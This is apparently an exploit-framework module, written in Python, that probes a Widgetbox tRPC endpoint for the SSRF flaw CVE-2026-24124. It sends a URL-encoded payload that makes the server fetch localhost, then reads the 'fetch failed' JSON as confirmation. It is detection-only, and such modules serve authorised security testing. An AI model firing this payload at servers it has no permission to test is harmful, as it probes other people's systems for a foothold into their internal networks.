#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""CVE-2026-24124 — Widgetbox widget.app.ping SSRF."""

from kittysploit import *
from lib.protocols.http.http_client import Http_client

_PATH = (
    "/api/trpc/widget.app.ping?batch=1"
    "&input=%7B%220%22%3A%7B%22json%22%3A%7B%22url%22%3A%22http%3A%2F%2Flocalhost%3A1%2F%22%7D%7D%7D"
)


class Module(Auxiliary, Http_client):
    __info__ = {
        "name": "Widgetbox CVE-2026-24124 SSRF probe",
        "description": "widget.app.ping fetches http://localhost:1/ and returns fetch failed JSON.",
        "author": ["KittySploit Team"],
        "cve": ["CVE-2026-24124"],
        "references": ["https://nvd.nist.gov/vuln/detail/CVE-2026-24124"],
        "tags": ["widgetbox", "ssrf", "cve-2026-24124", "auxiliary"],
        "agent": {
            "approval_required": True,
            "produces": ["network_probe"],
            "chain": {
                "suggested_followups": ["scanner/http/widgetbox_cve_2026_24124_detect"],
            },
        },
    }

    def run(self):
        r = self.http_request(
            "GET",
            _PATH,
            headers={"Accept": "application/json"},
            allow_redirects=False,
        )
        if not r or int(r.status_code or 0) != 200:
            print_error("ping SSRF request failed")
            return False
        body = r.text or ""
        if '"url":"http://localhost:1/"' not in body or '"error":"fetch failed"' not in body:
            print_error("SSRF oracle JSON not matched")
            return False
        print_success("Widgetbox server-side fetch to localhost confirmed")
        self.set_info(severity="high", cve="CVE-2026-24124")
        return True